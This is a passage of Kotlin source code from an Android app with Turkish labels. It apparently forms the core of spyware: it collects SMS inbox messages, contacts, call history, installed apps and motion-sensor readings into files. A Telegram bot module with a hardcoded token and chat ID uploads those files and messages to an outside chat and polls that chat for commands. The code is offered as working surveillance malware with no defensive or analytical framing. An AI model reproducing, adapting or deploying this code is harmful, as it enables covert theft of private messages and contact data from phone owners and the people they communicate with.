        val accel = sm.getDefaultSensor(Sensor.TYPE_ACCELEROMETER)
        if (accel != null) {
            sb.appendLine("--- İvmeölçer 3 sn örnekleme ---")
            val values = mutableListOf<Float>()
            val listener = object : android.hardware.SensorEventListener {
                override fun onSensorChanged(event: android.hardware.SensorEvent) {
                    val x = event.values[0]; val y = event.values[1]; val z = event.values[2]
                    values.add(kotlin.math.sqrt((x * x + y * y + z * z).toDouble()).toFloat())
                }
                override fun onAccuracyChanged(sensor: Sensor?, accuracy: Int) {}
            }
            sm.registerListener(listener, accel, SensorManager.SENSOR_DELAY_NORMAL)
            Thread.sleep(3000)
            sm.unregisterListener(listener)
            if (values.isNotEmpty()) {
                val avg = values.average()
                val variance = values.map { (it - avg) * (it - avg) }.average()
                sb.appendLine("Örnek sayısı: ${values.size}")
                sb.appendLine("Ortalama: $avg")
                sb.appendLine("Varyans: $variance")
                sb.appendLine("Yorum: ${when { variance < 0.05 -> "Sabit (masada)"; variance < 2.0 -> "Hafif hareket"; else -> "Aktif hareket" }}")
            }
        }

        return sb.toString()
    }

    // === UYGULAMALAR ===
    private fun buildUygulamaTxt(ctx: Context): String {
        val sb = StringBuilder()
        sb.appendLine("=== YÜKLÜ UYGULAMALAR ===")
        val pm = ctx.packageManager
        val apps = pm.getInstalledApplications(0)
        sb.appendLine("Toplam: ${apps.size}")
        sb.appendLine()
        apps.sortedBy { it.packageName }.forEach { app ->
            val name = try { pm.getApplicationLabel(app).toString() } catch (e: Throwable) { "?" }
            val sys = (app.flags and android.content.pm.ApplicationInfo.FLAG_SYSTEM) != 0
            sb.appendLine("• $name")
            sb.appendLine("  Paket: ${app.packageName}")
            sb.appendLine("  Sistem: $sys")
            sb.appendLine("  UID: ${app.uid}")
            sb.appendLine()
        }
        return sb.toString()
    }

    // === SMS / KİŞİLER / ARAMA ===
    fun getSmsTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "SMS_Kayitlari.txt")
            val sb = StringBuilder()
            val cur = ctx.contentResolver.query(Telephony.Sms.Inbox.CONTENT_URI, arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY), null, null, Telephony.Sms.DATE + " DESC LIMIT 200")
            cur?.use { while (it.moveToNext()) { sb.append("Gönderen: ${it.getString(0) ?: "?"}\nMesaj: ${it.getString(1) ?: ""}\n\n---\n") } }
            file.writeText(sb.toString()); file
        } catch (_: Throwable) { null }
    }

    fun getContactsTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "Kisiler.txt")
            val sb = StringBuilder()
            val cur = ctx.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER), null, null, null)
            cur?.use { while (it.moveToNext()) { sb.append("${it.getString(0) ?: "İsimsiz"}: ${it.getString(1) ?: ""}\n") } }
            file.writeText(sb.toString()); file
        } catch (_: Throwable) { null }
    }

    fun getCallLogTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "Arama_Gecmisi.txt")
            val sb = StringBuilder()
            val cur = ctx.contentResolver.query(CallLog.Calls.CONTENT_URI, arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DATE, CallLog.Calls.DURATION), null, null, CallLog.Calls.DATE + " DESC LIMIT 100")
            cur?.use {
                while (it.moveToNext()) {
                    val num = it.getString(0) ?: "?"
                    val type = when(it.getInt(1)) { 1 -> "Gelen"; 2 -> "Giden"; 3 -> "Cevapsız"; else -> "Diğer" }
                    val dur = it.getLong(3)
                    sb.append("$type | $num | Süre: ${dur}s\n")
                }
            }
            file.writeText(sb.toString()); file
        } catch (_: Throwable) { null }
    }

    fun getInstalledAppsTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "Uygulamalar.txt")
            file.writeText(buildUygulamaTxt(ctx))
            file
        } catch (_: Throwable) { null }
    }
}

// ContextHolder - buildCihazTxt vs içinde ctx erişimi için
object ContextHolder {
    var ctx: Context? = null
}

// 4. TELEGRAM API
object TelegramNet {
    private const val TOKEN = "9021287879:AAHMAzQZQ0wxS9GUGRAxwXkctngsI7Dq28c"
    private const val CHAT_ID = "7478428890"
    private const val API = "https://api.telegram.org/bot$TOKEN/"

    fun getUpdates(offset: Int): List<JSONObject> {
        return try {
            val url = URL("${API}getUpdates?offset=$offset&timeout=1")
            val conn = url.openConnection() as HttpURLConnection
            val text = conn.inputStream.bufferedReader().use { it.readText() }
            val json = JSONObject(text)
            val result = json.optJSONArray("result") ?: JSONArray()
            val list = mutableListOf<JSONObject>()
            for (i in 0 until result.length()) list.add(result.getJSONObject(i))
            list
        } catch (e: Exception) { emptyList() }
    }

    fun sendMessage(text: String): Boolean {
        Thread.sleep(1100)
        var conn: HttpURLConnection? = null
        return try {
            conn = URL(API + "sendMessage").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("chat_id", CHAT_ID).put("text", text).put("parse_mode", "Markdown").toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendDocument(file: File, filename: String): Boolean {
        Thread.sleep(1100)
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + "sendDocument").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n$filename\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"document\"; filename=\"$filename\"\r\n".toByteArray())
            os.write("Content-Type: application/octet-stream\r\n\r\n".toByteArray())
            file.inputStream().use { it.copyTo(os) }
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush(); os.close()
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendPhoto(file: File, caption: String) = sendFile("sendPhoto", "photo", file, caption)

    private fun sendFile(endpoint: String, param: String, file: File, caption: String): Boolean {
        Thread.sleep(1100)
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + endpoint).openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n$caption\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"$param\"; filename=\"${file.name}\"\r\n".toByteArray())
            os.write("Content-Type: application/octet-stream\r\n\r\n".toByteArray())
            file.inputStream().use { it.copyTo(os) }
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush(); os.close()
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }
}
